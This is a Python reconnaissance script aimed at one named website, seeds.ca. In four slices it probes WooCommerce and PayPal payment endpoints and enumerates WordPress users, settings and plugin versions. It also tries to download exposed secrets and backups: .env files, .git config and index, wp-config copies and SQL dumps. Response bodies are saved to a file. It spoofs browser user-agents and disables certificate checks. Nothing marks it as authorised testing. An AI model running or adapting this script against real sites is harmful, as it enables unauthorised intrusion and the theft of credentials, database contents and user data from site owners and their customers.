import json, re, sys, random
import requests
requests.packages.urllib3.disable_warnings()
slice_id = sys.argv[1] if len(sys.argv)>1 else "0"
UAS = [
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
 "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
]
S = requests.Session()
S.headers.update({"User-Agent": UAS[int(slice_id)%len(UAS)], "Accept":"text/html,application/json,application/xhtml+xml,*/*;q=0.8",
  "Accept-Language":"en-CA,en;q=0.9","Accept-Encoding":"gzip, deflate, br","Connection":"keep-alive"})
def log(*a): print(*a, flush=True)
BASE="https://seeds.ca"
SLICES = {
 "1": [("POST","/?wc-ajax=ppc-sdk-v6-client-token",{"nonce":""}),
       ("GET","/?wc-ajax=ppc-sdk-v6-client-token",None),
       ("GET","/wp-json/wc/store",None),
       ("GET","/wp-json/wc/store/v1/cart",None),
       ("GET","/wp-json/woocommerce-paypal-payments",None),
       ("GET","/?wc-ajax=get_refreshed_fragments",{"nonce":""}),
       ("GET","/wp-json/wc/store/products",None)],
 "2": [("GET","/wp-json/wp/v2/users",None),
       ("GET","/wp-json/wp/v2/users?per_page=100&context=view",None),
       ("GET","/wp-json/wp-toolkit/api",None),
       ("GET","/wp-json/wp-abilities/v1",None),
       ("GET","/wp-json/redirection/v1",None),
       ("GET","/wp-json/monsterinsights/v1",None),
       ("GET","/wp-json/wp/v2/types",None),
       ("GET","/wp-json/wp/v2/settings",None)],
 "3": [("GET","/",None),
       ("GET","/wp-content/plugins/woocommerce-paypal-payments/readme.txt",None),
       ("GET","/wp-content/plugins/woocommerce/readme.txt",None),
       ("GET","/wp-content/plugins/litespeed-cache/readme.txt",None),
       ("GET","/wp-content/plugins/wordfence/readme.txt",None),
       ("GET","/wp-content/plugins/elementor/readme.txt",None),
       ("GET","/wp-content/plugins/woocommerce-paypal-payments/changelog.txt",None),
       ("GET","/wp-content/plugins/",None)],
 "4": [("GET","/.env/",None),("GET","/.env.",None),("GET","/.env~",None),("GET","/.env.save",None),
       ("GET","/.git",None),("GET","/.git/config/",None),("GET","/.git/index",None),
       ("GET","/wp-config.php.txt",None),("GET","/wp-config.txt",None),("GET","/wp-config.php.orig",None),
       ("GET","/backup.sql",None),("GET","/seeds.sql",None),("GET","/dump.sql",None),
       ("GET","/wp-content/uploads/2024/",None),("GET","/wp-content/backups/",None)],
}
items = SLICES[slice_id]
out={"slice":slice_id,"base":BASE,"res":{}}
for meth,p,data in items:
    url=BASE+p
    try:
        if meth=="POST": r=S.post(url,data=data,timeout=25,verify=False,allow_redirects=True)
        else: r=S.get(url,timeout=25,verify=False,allow_redirects=True)
    except Exception as e:
        out["res"][meth+" "+p]={"err":str(e)[:120]}; log("ERR",meth,p,str(e)[:90]); continue
    b=r.text or ""
    rec={"s":r.status_code,"len":len(b),"ct":r.headers.get("content-type","")[:60],"body":b[:6000]}
    out["res"][meth+" "+p]=rec
    log(meth,url,rec["s"],rec["len"],"|",b[:120].replace("\n"," "))
json.dump(out,open("seeds2_out_%s.json"%slice_id,"w"),indent=1)
log("DONE slice",slice_id)
